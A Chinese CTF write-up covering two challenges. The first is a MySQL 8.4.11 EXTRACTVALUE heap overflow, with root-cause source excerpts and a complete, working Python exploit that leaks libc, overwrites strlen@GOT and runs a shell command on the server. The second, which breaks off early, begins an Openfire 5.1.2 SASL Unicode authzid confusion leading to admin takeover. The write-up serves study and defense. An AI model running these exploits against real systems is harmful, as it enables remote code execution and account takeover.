---
title: "QWB 2026 mysql-shop && happycms 题解"
slug: "qwb-2026-writeup"
date: 2026-11-28T12:00:00+08:00
description: "MySQL CDATA 堆越界写与 Openfire SASL Unicode 身份授权混淆的实验记录。"
categories: ["CTF"]
tags: ["QWB", "MySQL", "Openfire"]
tocOpen: true
---

## mysql-shop



### 0. 提交信息

- 研究者及联系方式：未提供。主页中的 `Laboris` 是题目要求的展示文本，不能据此确定研究者署名。
- 厂商及产品：Oracle MySQL Server；测试版本为官方 `mysql:8.4.11` 容器中的 x86-64 `mysqld`。
- 漏洞类型：XML CDATA 长度下溢导致堆越界写；本环境已验证远程命令执行（CWE-190、CWE-787 为技术分类，不是厂商定级）。
- 本次实验与验证日期：2026-11-28；最初发现日期未知。
- CVE 对应关系：未确认；ZDI 案件编号：未知。

### 1. 漏洞标题

Oracle MySQL Server 8.4.11 `EXTRACTVALUE` 未终止 CDATA 堆越界写，可由低权限 SQL 账号组合为远程命令执行。

### 2. 漏洞概述

Mallory 持有题目提供的 `player` 账号，仅能 `SELECT sample_store.*`，却能向 MySQL 的 `EXTRACTVALUE` 传入未终止 CDATA，使 XML 文本节点获得无效的超大长度。后续节点渲染越界改写堆对象。她借助带 NUL 的长用户变量名布置该对象，泄露 libc 指针、改写可写的 `strlen@GOT`，最后让 SELECT 列名进入 `system`。在授权 VM 中，数据库容器执行命令，HTTP 主页变为 `pwned by Laboris`。

该链**需要现有的低权限 `player` 凭据**；没有证明匿名、无账号的利用。无需数据库管理员权限或用户交互，利用途径只使用 MySQL TCP/3306；HTTP/80 只用于验证。测试拓扑为 Debian 13.8 VM 中的 MySQL 8.4.11 与 Nginx 容器，共享站点卷；数据库用户能够写入 `/srv/www/index.html`。这个 RCE 还依赖所测非 PIE、可写 GOT 的二进制、所测 libc 的 `strlen` IFUNC 偏移、回退到系统命令的 SQL 元数据路径，以及允许反斜杠转义的 SQL mode。其他部署是否满足这些条件未知。

在可取得的发布标签中，8.4.0–8.4.11 均保留导致错误长度的分支；8.4.13 与 8.4.13.1 的源码有修复。公开仓库没有可核对的 8.4.12 标签，因此不把它列为已逐版检查的源码快照。核对提交历史可见，[2006 年的 Bug#18285 变更](https://github.com/mysql/mysql-server/commit/9bf1fb4c198f6a80dbee8d0ff3e2f279a415ba89)引入 CDATA 扫描及减去开头九字节、结尾三字节的处理，却没有在扫描不到结束符时拒绝该节点；[2026 年的 Bug#39905057 变更](https://github.com/mysql/mysql-server/commit/295b58e4d3be9cac3c9f8cf953255a7f89682e6e)增加了未终止 CDATA 的错误路径，且已包含在 8.4.13 标签中。8.4.0 是**最早核对到受影响源码的 8.4 发布版**，并非断言整个产品的首个受影响版本；未逐一核对 2006 年以来的发布版。

### 3. 漏洞根因分析

#### 入口与 XML 错误长度

我们从 `player` 发出的 `SELECT EXTRACTVALUE(...)` 开始。`Item_func_xml_extractvalue::val_str` 求出 XML 参数，调用解析器，再渲染 XPath 节点集。下列方法的失败分支会把解析错误变成 SQL NULL；本输入没有进入那个分支。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2481-2497`**

```c++
String *Item_func_xml_extractvalue::val_str(String *str) {
  String *res;
  null_value = false;
  if (!nodeset_func && parse_xpath(args[1])) {
    assert(is_nullable());
    null_value = true;
    return nullptr;
  }

  tmp_value.set("", 0, collation.collation);
  if (!nodeset_func || !(res = args[0]->val_str(str)) ||
      !parse_xml(res, &pxml) || !(res = nodeset_func->val_str(&tmp_value))) {
    null_value = true;
    return nullptr;
  }
  return res;
}
```

解析包装函数注册 `xml_value` 为回调，然后把整个输入交给 `my_xml_parse`。解析器返回成功时，后续节点渲染继续执行。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2444-2479`**

```c++
static bool parse_xml(String *raw_xml, ParsedXML *parsed_xml_buf) {
  MY_XML_PARSER p;
  MY_XML_USER_DATA user_data;
  int rc;

  parsed_xml_buf->clear();

  /* Prepare XML parser */
  my_xml_parser_create(&p);
  p.flags = MY_XML_FLAG_RELATIVE_NAMES | MY_XML_FLAG_SKIP_TEXT_NORMALIZATION;
  user_data.level = 0;
  user_data.pxml = parsed_xml_buf;
  user_data.parent = 0;
  my_xml_set_enter_handler(&p, xml_enter);
  my_xml_set_value_handler(&p, xml_value);
  my_xml_set_leave_handler(&p, xml_leave);
  my_xml_set_user_data(&p, &user_data);

  /* Add root node */
  p.current_node_type = MY_XML_NODE_TAG;
  xml_enter(&p, raw_xml->ptr(), 0);

  /* Execute XML parser */
  if ((rc = my_xml_parse(&p, raw_xml->ptr(), raw_xml->length())) != MY_XML_OK) {
    char buf[128];
    snprintf(buf, sizeof(buf) - 1, "parse error at line %d pos %lu: %s",
             my_xml_error_lineno(&p) + 1,
             static_cast<ulong>(my_xml_error_pos(&p)) + 1,
             my_xml_error_string(&p));
    push_warning_printf(current_thd, Sql_condition::SL_WARNING, ER_WRONG_VALUE,
                        ER_THD(current_thd, ER_WRONG_VALUE), "XML", buf);
  }
  my_xml_parser_free(&p);

  return rc == MY_XML_OK;
}
```

扫描器先把 `a.beg` 与 `a.end` 都设为 CDATA 起点。对于 PoC 中没有 `]]>` 的后缀，循环不更新 `a.end`，却仍把 token 标成 `MY_XML_CDATA`。

**MySQL 8.4.11, `strings/xml.cc:164-185`**

```c++
  a->beg = p->cur;
  a->end = p->cur;

  if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<!--"))) {
    for (; p->cur < p->end; p->cur++) {
      if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("-->"))) {
        p->cur += 3;
        break;
      }
    }
    a->end = p->cur;
    lex = MY_XML_COMMENT;
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    lex = MY_XML_CDATA;
```

解析器对这个 token 无条件令 `a.beg += 9`、`a.end -= 3`。因此实际差值为 `-12`；转为 64 位 `size_t` 后是 `2^64 - 12`。代码没有在回调前拒绝未终止的 CDATA。

**MySQL 8.4.11, `strings/xml.cc:335-350`**

```c++
  while (p->cur < p->end) {
    MY_XML_ATTR a;
    if (p->cur[0] == '<') {
      int lex;
      int question = 0;
      int exclam = 0;

      lex = my_xml_scan(p, &a);

      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

`my_xml_value` 只是调用先前注册的回调，回调把错误长度存为节点的 `beg/end` 指针；它在此处尚未复制数据。

**MySQL 8.4.11, `strings/xml.cc:221-223`**

```c++
static int my_xml_value(MY_XML_PARSER *st, const char *str, size_t len) {
  return (st->value) ? (st->value)(st, str, len) : MY_XML_OK;
}
```

**MySQL 8.4.11, `sql/item_xmlfunc.cc:2396-2407`**

```c++
int xml_value(MY_XML_PARSER *st, const char *attr, size_t len) {
  auto *data = reinterpret_cast<MY_XML_USER_DATA *>(st->user_data);
  MY_XML_NODE node;

  node.parent = data->parent;  // Set parent for the new text node to old parent
  node.level = data->level;
  node.type = MY_XML_NODE_TEXT;
  node.beg = attr;
  node.end = attr + len;
  data->pxml->push_back(node);
  return MY_XML_OK;
}
```

XPath 节点集渲染随后把该文本节点长度传给 `String::append`。目标使用的字符集走 ASCII 兼容分支；`m_length + arg_length` 发生回绕，而 `memcpy` 仍收到极大长度。隔离副本的调试记录在这一调用处测到 `18446744073709551604`，并观察到邻接堆对象被改写。

**MySQL 8.4.11, `sql/item_xmlfunc.cc:162-184`**

```c++
  String *val_str(String *str) override {
    XPathFilter res;
    val_nodeset(&res);
    ActiveNodes active(pxml.size(), false);
    for (auto &flt : res) {
      for (uint j = 0; j < pxml.size(); j++) {
        const MY_XML_NODE *node = &pxml[j];
        if (node->type == MY_XML_NODE_TEXT && node->parent == flt.num)
          active[j] = true;
      }
    }

    str->length(0);
    str->set_charset(collation.collation);
    for (uint i = 0; i < pxml.size(); i++) {
      if (active[i]) {
        const MY_XML_NODE *node = &pxml[i];
        if (str->length()) str->append(" ", 1, &my_charset_latin1);
        str->append(node->beg, node->end - node->beg);
      }
    }
    return str;
  }
```

**MySQL 8.4.11, `sql-common/sql_string.cc:435-457`**

```c++
bool String::append(const char *s, size_t arg_length) {
  if (!arg_length) return false;

  /*
    For an ASCII incompatible string, e.g. UCS-2, we need to convert
  */
  if (m_charset->mbminlen > 1) {
    const size_t add_length = arg_length * m_charset->mbmaxlen;
    uint dummy_errors;
    if (mem_realloc(m_length + add_length)) return true;
    m_length += copy_and_convert(m_ptr + m_length, add_length, m_charset, s,
                                 arg_length, &my_charset_latin1, &dummy_errors);
    return false;
  }

  /*
    For an ASCII compatible string we can just append.
  */
  if (mem_realloc_exp(m_length + arg_length)) return true;
  memcpy(m_ptr + m_length, s, arg_length);
  m_length += arg_length;
  return false;
}
```

#### 可控对象、地址泄露和写入

PoC 用带 `\0` 的引号变量名布置持久对象。语法允许 `@` 后接文本 token；词法器在本环境的 SQL mode 下把 `\0` 解码为 NUL。`NO_BACKSLASH_ESCAPES` 不在目标的 `@@sql_mode` 中，这一条件由实际查询确认。

**MySQL 8.4.11, `sql/sql_yacc.yy:11456-11470`**

```c++
in_expression_user_variable_assignment:
          '@' ident_or_text SET_VAR expr
          {
            push_warning(YYTHD, Sql_condition::SL_WARNING,
                         ER_WARN_DEPRECATED_SYNTAX,
                         ER_THD(YYTHD, ER_WARN_DEPRECATED_USER_SET_EXPR));
            $$ = NEW_PTN PTI_variable_aux_set_var(@$, $2, $4);
          }
        ;

rvalue_system_or_user_variable:
          '@' ident_or_text
          {
            $$ = NEW_PTN PTI_user_variable(@$, $2);
          }
```

**MySQL 8.4.11, `sql/sql_lex.cc:1086-1103`**

```c++
          if (!(lip->m_thd->variables.sql_mode & MODE_NO_BACKSLASH_ESCAPES) &&
              *str == '\\' && str + 1 != end) {
            switch (*++str) {
              case 'n':
                *to++ = '\n';
                break;
              case 't':
                *to++ = '\t';
                break;
              case 'r':
                *to++ = '\r';
                break;
              case 'b':
                *to++ = '\b';
                break;
              case '0':
                *to++ = 0;  // Ascii null
                break;
```

变量名检查的循环以 NUL 作为结束条件，但对象分配使用 `name.length()`。因此前半部分通过长度检查，后半部分仍改变 `user_var_entry` 的分配大小；这是一项布局辅助条件，本身不是越界写。

**MySQL 8.4.11, `sql/table.cc:3783-3812`**

```c++
bool check_column_name(const Name_string &namestring) {
  size_t valid_length = 0;
  bool length_error = false;
  if (validate_string(system_charset_info, namestring.ptr(),
                      namestring.length(), &valid_length, &length_error)) {
    return true;
  }
  const char *name = namestring.ptr();
  // name length in symbols
  size_t name_length = 0;
  bool last_char_is_space = true;
  const char *name_end = name + namestring.length();
  const bool is_multibyte = use_mb(system_charset_info);

  while (*name) {
    last_char_is_space = my_isspace(system_charset_info, *name);
    if (is_multibyte) {
      const int len = my_ismbchar(system_charset_info, name, name_end);
      if (len) {
        name += len;
        name_length++;
        continue;
      }
    }
    name++;
    name_length++;
  }
  /* Error if empty or too long column name */
  return last_char_is_space || (name_length > NAME_CHAR_LEN);
}
```

**MySQL 8.4.11, `sql/item_func.cc:6079-6094`**

```c++
user_var_entry *user_var_entry::create(THD *thd, const Name_string &name,
                                       const CHARSET_INFO *cs) {
  if (check_column_name(name)) {
    my_error(ER_ILLEGAL_USER_VAR, MYF(0), name.ptr());
    return nullptr;
  }

  user_var_entry *entry;
  const size_t size =
      ALIGN_SIZE(sizeof(user_var_entry)) + (name.length() + 1) + extra_size;
  if (!(entry = (user_var_entry *)my_malloc(key_memory_user_var_entry, size,
                                            MYF(MY_WME | ME_FATALERROR))))
    return nullptr;
  entry->init(thd, name, cs);
  return entry;
}
```

对象字段依次包含 `m_ptr`、`m_length`、`m_type` 和 `m_owner`。PoC 把 `m_ptr` 指向可写的 `strlen@GOT`、把长度设为 16，并令 `m_owner` 指向目标映像内一段可用的零初始化锁存储。`SELECT HEX(@victim)` 于是读出 GOT 中的 libc 指针；这一泄露已在 VM 上观察到。

**MySQL 8.4.11, `sql/item_func.h:3110-3136`**

```c++
  static const size_t extra_size = sizeof(double);
  char *m_ptr;         ///< Value
  size_t m_length;     ///< Value length
  Item_result m_type;  ///< Value type
  THD *m_owner;
  /**
    Set to the id of the most recent query that has used the variable.
    Used in binlogging: When set, there is no need to add a reference to this
    variable to the binlog. Imagine it is this:

        INSERT INTO t SELECT @a:=10, @a:=@a+1.

    Then we have a Item_func_get_user_var (because of the `@a+1`) so we
    think we have to write the value of `@a` to the binlog. But before that,
    we have a Item_func_set_user_var to create `@a` (`@a:=10`), in this we mark
    the variable as "already logged" so that it won't be logged
    by Item_func_get_user_var (because that's not necessary).
  */
  query_id_t m_used_query_id;

 public:
  user_var_entry() = default; /* Remove gcc warning */

  THD *owner_session() const { return m_owner; }

  Simple_cstring entry_name;  // Variable name
  DTCollation collation;      // Collation with attributes
```

写入阶段给该变量赋 15 字节字符串。`store` 传给 `mem_realloc` 的长度为 16，恰好等于伪造的 `m_length`，所以它不调用 `my_realloc`，而直接写入 `m_ptr`。前八字节是计算出的 `system` 地址，后七字节保留相邻 GOT 指针，末尾 NUL 覆盖其原本为零的高字节。

**MySQL 8.4.11, `sql/item_func.cc:6096-6112`**

```c++
bool user_var_entry::mem_realloc(size_t length) {
  if (length <= extra_size) {
    /* Enough space to store value in value struct */
    free_value();
    m_ptr = internal_buffer_ptr();
  } else {
    /* Allocate an external buffer */
    if (m_length != length) {
      if (m_ptr == internal_buffer_ptr()) m_ptr = nullptr;
      if (!(m_ptr = (char *)my_realloc(
                key_memory_user_var_entry_value, m_ptr, length,
                MYF(MY_ALLOW_ZERO_PTR | MY_WME | ME_FATALERROR))))
        return true;
    }
  }
  return false;
}
```

**MySQL 8.4.11, `sql/item_func.cc:6126-6149`**

```c++
bool user_var_entry::store(const void *from, size_t length, Item_result type) {
  assert_locked();

  // Store strings with end \0
  if (mem_realloc(length + (type == STRING_RESULT))) return true;
  if (type == STRING_RESULT) m_ptr[length] = 0;  // Store end \0

  // Avoid memcpy of a my_decimal object, use copy CTOR instead.
  if (type == DECIMAL_RESULT) {
    assert(length == sizeof(my_decimal));
    const my_decimal *dec = static_cast<const my_decimal *>(from);
    dec->sanity_check();
    new (m_ptr) my_decimal(*dec);
  } else if (length > 0) {
    memcpy(m_ptr, from, length);
  }

  m_length = length;
  m_type = type;

  set_used_query_id(current_thd->query_id);

  return false;
}
```

#### 命令触发与修复

协议在发送 SELECT 列元数据时对列名调用 `strlen`。PoC 使用命令字符串作为 SELECT 字面量，目标构建把它作为 `field->col_name`；本地 GDB 跟踪确认了实参。GOT 槽已改为 `system` 后，这个调用执行 `printf 'pwned by Laboris' > /srv/www/index.html`，并由目标 HTTP 响应证实文件内容改变。

**MySQL 8.4.11, `sql/protocol_classic.cc:3179-3189`**

```c++
  if (has_client_capability(CLIENT_PROTOCOL_41)) {
    if (store_string(STRING_WITH_LEN("def"), cs) ||
        store_string(field->db_name, strlen(field->db_name), cs) ||
        store_string(field->table_name, strlen(field->table_name), cs) ||
        store_string(field->org_table_name, strlen(field->org_table_name),
                     cs) ||
        store_string(field->col_name, strlen(field->col_name), cs) ||
        store_string(field->org_col_name, strlen(field->org_col_name), cs) ||
        packet->mem_realloc(packet->length() + 12)) {
      send_metadata = false;
      return true;
```

MySQL 8.4.13 的源码增加了专门的未终止 CDATA token，并在执行减法前返回 XML 错误。以下是已核对的发布标签源码；尚未对 8.4.13 运行相同 PoC。

**MySQL 8.4.13, `strings/xml.cc:179-193`**

```c++
  } else if (!my_xml_parser_prefix_cmp(p, STRING_WITH_LEN("<![CDATA["))) {
    p->cur += 9;
    for (; p->cur < p->end - 2; p->cur++) {
      if (p->cur[0] == ']' && p->cur[1] == ']' && p->cur[2] == '>') {
        p->cur += 3;
        a->end = p->cur;
        break;
      }
    }
    if (a->end == a->beg) {
      p->cur = p->end;
      a->end = p->cur;
      lex = MY_XML_CDATA_UNTERMINATED;
    } else
      lex = MY_XML_CDATA;
```

**MySQL 8.4.13, `strings/xml.cc:352-363`**

```c++
      if (MY_XML_COMMENT == lex) continue;

      if (lex == MY_XML_CDATA_UNTERMINATED) {
        sprintf(p->errstr, "unexpected END-OF-INPUT");
        return MY_XML_ERROR;
      }

      if (lex == MY_XML_CDATA) {
        a.beg += 9;
        a.end -= 3;
        my_xml_value(p, a.beg, (size_t)(a.end - a.beg));
        continue;
```

修复应保证结束分隔符实际存在、`end >= beg`，并在任何指针差转为无符号长度之前返回错误。回归测试应覆盖无结束符、正常 CDATA、较长前缀以及低权限 SELECT 路径。

### 4. 漏洞复现

测试环境为 x86-64 Debian 13.8 VM 内的官方 MySQL 8.4.11 容器，数据库镜像内为 Oracle Linux 9 用户态；攻击端使用 Python 3.14.6 与 PyMySQL 1.4.6。`SHOW GRANTS` 实际返回 `USAGE ON *.*` 与 `SELECT ON sample_store.*`，`@@secure_file_priv` 为 `NULL`，`@@sql_mode` 不含 `NO_BACKSLASH_ESCAPES`。因此普通 SQL 文件导出并非本次写主页的路径。

PoC 文件为 `poc/exploit_mysql_shop.py`，SHA-256：`d8edd4e9e95650753d316032d0f96afb0db691e46f95bf299215b59f7cf2ac0f`。报告包内运行时，需通过 `--password` 或 `MYSQL_SHOP_PASSWORD` 提供题目中的 `player` 密码；不在报告内保存凭据。依赖 PyMySQL，命令从本报告目录执行：

```bash
python3 poc/exploit_mysql_shop.py --password "$MYSQL_SHOP_PASSWORD"
```

这个发现针对 **MySQL 协议**，没有触发漏洞的 HTTP 请求。原始 MySQL 线包未保存。已运行脚本通过 PyMySQL 的 `cursor.execute` 发出 `SELECT EXTRACTVALUE(%s, '/')`、`SELECT HEX(@victim)`、`SELECT HEX(@victim:=%s)` 和 `SELECT %s` 等 COM\_QUERY 语句；这描述的是实际 PoC 源码的输入，**不是伪称抓取的原始线包**。下方完整源码逐字节确定变量名、XML 后缀和赋值载荷。XML 参数由 `b"P" * 352 + b"<![CDATA[" + forged_suffix()` 构成，CDATA 不含结束符；最后一个 SELECT 的参数为写入共享主页的 shell 命令。

本地对照：闭合 CDATA 加长注释的八次预热查询均正常完成；未闭合 CDATA 的利用查询在本地同镜像副本产生 libc 泄露，GDB 硬件监视点记录 GOT 写入，命令创建的标记文件在副本内确实存在。目标 VM 首次未经预热的试验未命中布局；随后按 PoC 的八次合法预热完成完整链条。先前 HTTP 响应包含 `<h1>Sample store</h1>`，首次成功后独立 `curl` 得到 `pwned by Laboris`。交付的独立程序又在目标上运行一次，实际输出：

```txt
attempt 1: heap grooming
libc=0x7fc03f45b000 system=0x7fc03f4aa520
verified http://192.168.100.123/: pwned by Laboris
```

`python3 -m py_compile` 已通过；上述目标输出是程序真实运行记录。报告没有 8.4.13 的运行结果。脚本会改写主页，失败布局也可能使 `mysqld` 重启；演示环境可通过题目快照恢复。用户要求保留成功后的主页，因此未做清理。

完整、与附件逐字节一致的 Python PoC：

```py
#!/usr/bin/env python3
"""MySQL 8.4.11 mysql-shop RCE, using only the supplied player SQL account.

Requires PyMySQL. The default target and password are read from the challenge
bundle; --password or MYSQL_SHOP_PASSWORD can override the latter.
"""

import argparse
import os
from pathlib import Path
import re
import struct
import time
from urllib.request import urlopen

import pymysql


GOT_STRLEN = 0x3C41488
STRLEN_LIBC_OFFSET = 0x16F7E0  # Resolved IFUNC in the supplied VM image/CPU.
SYSTEM_LIBC_OFFSET = 0x4F520
FAKE_OWNER = 0x4124E38  # LOCK_thd_data lands at zero-filled BSS 0x4126000.
PREFIX_LENGTH = 352
PAD_LENGTH = 359
NAME_TAIL = 269
WARMUP_FILLS = (0, 1, 2, 3, 4, 5, 3, 3)
HOME_TEXT = "pwned by Laboris"
HOME_COMMAND = "printf 'pwned by Laboris' > /srv/www/index.html"


def challenge_password() -> str:
    override = os.environ.get("MYSQL_SHOP_PASSWORD")
    if override:
        return override
    challenge = (Path(__file__).resolve().parent.parent / "timu.txt").read_text()
    match = re.search(r"player（密码([^）]+)）", challenge)
    if not match:
        raise ValueError("player password not found in timu.txt")
    return match.group(1)


def connect(args):
    return pymysql.connect(
        host=args.host,
        port=args.port,
        user="player",
        password=args.password,
        database="sample_store",
        connect_timeout=5,
        read_timeout=15,
    )


def variable_name(marker: str, pad: str) -> str:
    # The SQL lexer turns \\0 into NUL. check_column_name stops at NUL, while
    # user_var_entry::create allocates according to the full decoded length.
    return "A\\0" + marker + pad * max(0, NAME_TAIL - len(marker))


def setup_heap(cursor, fill_count: int) -> str:
    for index in range(fill_count):
        name = variable_name(f"f{index:04x}", "C")
        cursor.execute("SELECT @'" + name + "':=1")
        cursor.fetchall()

    cursor.execute(f"SELECT @pad:=REPEAT('A',{PAD_LENGTH})")
    cursor.fetchall()
    victim = variable_name("0000", "B")
    cursor.execute("SELECT @'" + victim + "':=1")
    cursor.fetchall()
    cursor.execute("SELECT @pad:=NULL")
    cursor.fetchall()
    return victim


def warmup(args, fill_count: int):
    # This valid XML has the same 352-byte text allocation and similar input
    # length as the vulnerable query; the trailing comment adds no output.
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[Q]]><!--" + b"R" * 510 + b"-->"
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, fill_count)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()
            cursor.execute("SELECT @'" + victim + "'")
            cursor.fetchall()


def forged_suffix() -> bytes:
    # The unterminated CDATA length wraps to SIZE_MAX-11. The exact image's
    # AVX512 memcpy writes our first 256 suffix bytes from output+353 onward.
    suffix = bytearray(b"Q" * 512)
    fields = {
        7: 0x195,                    # Adjacent malloc chunk header.
        15: (0x4D2 << 32) | 0x1B,
        23: 0x168,
        31: 0, 39: 0,               # entry_name fields, unused by lookup.
        47: GOT_STRLEN,              # user_var_entry::m_ptr.
        55: 16,                      # m_length includes space for final NUL.
        63: 0,                       # STRING_RESULT.
        71: FAKE_OWNER,              # m_owner for the assignment lock.
        79: 0, 87: 0, 95: 0,
        103: 0x3E7ECC0,              # utf8mb4 collation pointer.
        111: (3 << 32) | 2,
        119: 0,
    }
    for offset, value in fields.items():
        struct.pack_into("<Q", suffix, offset, value)
    return bytes(suffix)


def exploit_once(args):
    xml = b"P" * PREFIX_LENGTH + b"<![CDATA[" + forged_suffix()
    with connect(args) as connection:
        with connection.cursor() as cursor:
            victim = setup_heap(cursor, 3)
            cursor.execute("SELECT EXTRACTVALUE(%s, '/')", (xml,))
            cursor.fetchall()

            cursor.execute("SELECT HEX(@'" + victim + "')")
            observed = cursor.fetchone()[0]
            if not isinstance(observed, str) or len(observed) != 32:
                raise RuntimeError(f"heap layout missed (variable={observed!r})")
            leaked = bytes.fromhex(observed)
            strlen_address = struct.unpack("<Q", leaked[:8])[0]
            libc_base = strlen_address - STRLEN_LIBC_OFFSET
            if libc_base <= 0 or libc_base & 0xFFF or leaked[15] != 0:
                raise RuntimeError(f"unexpected GOT contents: {observed}")
            system_address = libc_base + SYSTEM_LIBC_OFFSET
            print(f"libc={libc_base:#x} system={system_address:#x}", flush=True)

            # user_var_entry::mem_realloc skips realloc when its forged
            # m_length matches new length+1. Preserve the next GOT pointer's
            # low seven bytes; its high byte is already zero.
            overwrite = struct.pack("<Q", system_address) + leaked[8:15]
            cursor.execute("SELECT HEX(@'" + victim + "':=%s)", (overwrite,))
            cursor.fetchall()

            # send_field_metadata calls strlen(field_name). Our chosen literal
            # becomes system(command) after the GOT write.
            cursor.execute("SELECT %s", (HOME_COMMAND,))
            cursor.fetchall()


def homepage_matches(url: str) -> tuple[bool, str]:
    with urlopen(url, timeout=5) as response:
        body = response.read(4096).decode("utf-8", errors="replace")
    return body.strip() == HOME_TEXT, body


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="192.168.100.123")
    parser.add_argument("--port", type=int, default=3306)
    parser.add_argument("--url", default="http://192.168.100.123/")
    parser.add_argument("--password", default=None)
    parser.add_argument("--attempts", type=int, default=3)
    args = parser.parse_args()
    args.password = args.password or challenge_password()

    for attempt in range(1, args.attempts + 1):
        print(f"attempt {attempt}: heap grooming", flush=True)
        try:
            for fill in WARMUP_FILLS:
                warmup(args, fill)
            exploit_once(args)
            ok, body = homepage_matches(args.url)
            if ok:
                print(f"verified {args.url}: {body.strip()}", flush=True)
                return 0
            print(f"command sent; homepage currently {body[:120]!r}", flush=True)
        except (pymysql.MySQLError, OSError, RuntimeError) as exc:
            print(f"attempt {attempt} failed: {exc}", flush=True)
        if attempt < args.attempts:
            time.sleep(3)  # Allow docker-compose to restart a crashed DB.

    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

### 5. 软件下载链接

- [MySQL 官方产品下载页](https://dev.mysql.com/downloads/mysql/)；[Docker Official Image 页面](https://hub.docker.com/_/mysql)。测试对象是题目 VM 提供的 `mysql:8.4.11` 镜像，公开旧标签目前是否可拉取未验证。
- 从目标镜像提取的 `mysqld` SHA-256 为 `b7fbad1d47baa9ed9ecaf4574d87a1f3c38ec279867502a3e5c9f9edf4ec3399`；完整容器镜像的 digest 未保存。对应 [MySQL 8.4.11 源码标签](https://github.com/mysql/mysql-server/tree/mysql-8.4.11) 已检查；此页是源码参考，不是运行包校验和。

### 6. 检测建议（可选）

可在可用的 SQL 审计记录中查找 `EXTRACTVALUE` 参数内含未终止 `<![CDATA[`、短时间内反复创建带转义 NUL 的长用户变量名及连接重建。堆损坏可能伴随 `mysqld` 异常退出；共享主页文件的意外变更可作为本拓扑的结果线索。这些是根据已验证输入提出的排查指标，未测试审计产品的覆盖率。优先升级到含该 CDATA 拒绝分支的版本，并限制不可信账号访问易受攻击的 SQL 函数。

### 7. 附件

- `poc/exploit_mysql_shop.py`：本报告完整列出的已运行网络 PoC，SHA-256 见第 4 节。
- 本报告包含精确源码节选、实际 SQL 输入构造及目标输出。目标二进制、libc、GDB 全量日志和原始 MySQL 抓包**不在此报告包内**；其中原始抓包从未保存。

### 8. 披露状态

MySQL 8.4.13 公开源码已有对应的未终止 CDATA 处理修复；本报告所述完整 RCE 链是否已公开、是否有对应 CVE，以及外部披露历史均未确认。本次工作没有向 Oracle、ZDI 或其他外部项目提交报告。ZDI 提交日期与研究者署名偏好未知。本文件是私下撰写的报告，不代表已提交。

## happycms



### 0. 提交信息

| 字段 | 内容 |
| --- | --- |
| 研究者 / 联系方式 | 未提供 / 未提供 |
| 厂商 / 产品 | Ignite Realtime / Openfire |
| 测试版本 | Openfire 5.1.2，`xmppserver-5.1.2.jar`，Manifest Implementation-Version 5.1.2 |
| 漏洞类别 | 身份授权混淆，跨账户密码修改及插件代码执行；可参照 CWE-863 |
| 发现日期 | 未确定；保留的实验记录日期为 2026-11-28 |
| CVE / ZDI 案件号 | 未知 / 未知 |

### 1. 漏洞标题

Ignite Realtime Openfire 5.1.2：SASL Unicode 身份授权混淆导致管理员账户接管与插件代码执行。

### 2. 漏洞概述

Mallory 起初没有任何账户或凭据。她通过 XMPP 带内注册创建 `admın`（中间字符为 U+0131 无点 i），用自己设置的密码作为 SASL PLAIN 认证身份 `authcid`，同时请求 `admin` 作为授权身份 `authzid`。服务器在默认的忽略大小写策略中使用 Java `equalsIgnoreCase`；它把数据库中不同的两个用户名当成相同身份，绑定了 `admin@192.168.247.128/laboris`。随后 Mallory 通过该会话重置真实管理员的口令，登录 HTTP 管理后台并上传 Java 插件。实验中的插件改写了公开首页，独立未登录 GET 返回 `Hacked by Laboris`。这里跨越的是 `authcid` 与 `authzid` 的账户身份边界；没有会话窃取、TLS 破解、预先持有的账户或 SSH 登录。

验证目标是获授权的 Ubuntu 24.04.3 x86\_64 实验 VM `192.168.247.128`，XMPP 5222，HTTP 管理端口 9090。链路要求带内注册、密码修改、`xmpp.auth.ignorecase` 和插件上传均启用，且已有 `admin` 账户。下列 5.1.2 JAR 的默认值支持这些设置；VM 的端到端运行证实当时的有效配置，其他部署的启用比例未知。运行记录只有一次完整成功结果，不能推断总体成功率。

我核对了从 VM 磁盘只读提取的 JAR、JADX 1.5.6 重建代码、PoC 和保留的运行记录。精确原始 HTTP 插件上传 POST 未保留；第 4 节明确记录这一证据缺口。

### 3. 漏洞根因分析

**预期边界。** 用户名在账户存储中不同，`admın` 的密码只能认证 `admın`，不能授权为 `admin`。Openfire 5.1.2 的受测主 JAR 来自 VM 磁盘 `../../extracted/openfire/lib/xmppserver-5.1.2.jar`，SHA-256 `7242ef85fc86f3bb762c63a5ee4a428634fbe81b47bfda3220891f8354c47e2e`。依赖 `../../extracted/openfire/lib/libidn-1.35.jar` 的 SHA-256 为 `9090d92c93fc270c592680090473aae73e59131db2b6291f62025fc2c158d32d`。以下 Java 片段是这两个 JAR 经 JADX 1.5.6 重建的代码；行号仅是重建输出的生成行号，并非原始源码行号。原始 `web.xml` 与 PoC 插件源码会分别标注。关键策略还由字节码检查确认：`DefaultAuthorizationPolicy` 调用 `String.equalsIgnoreCase`，`UserManager` 调用 `Stringprep.nodeprep`，`IQRegisterHandler` 使用上述默认值并调用 `User.setPassword`。

#### 3.1 可匿名注册的不同账户

注册处理器在未显式覆盖时把带内注册及密码修改设为 true。可读写的用户 provider 也是本次实验所需条件。

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/handler/IQRegisterHandler.java`, generated lines 93–96 (JADX 1.5.6, bounded exact excerpt).**

```java
        JiveGlobals.migrateProperty("register.inband");
        JiveGlobals.migrateProperty("register.password");
        registrationEnabled = JiveGlobals.getBooleanProperty("register.inband", true);
        canChangePassword = JiveGlobals.getBooleanProperty("register.password", true);
```

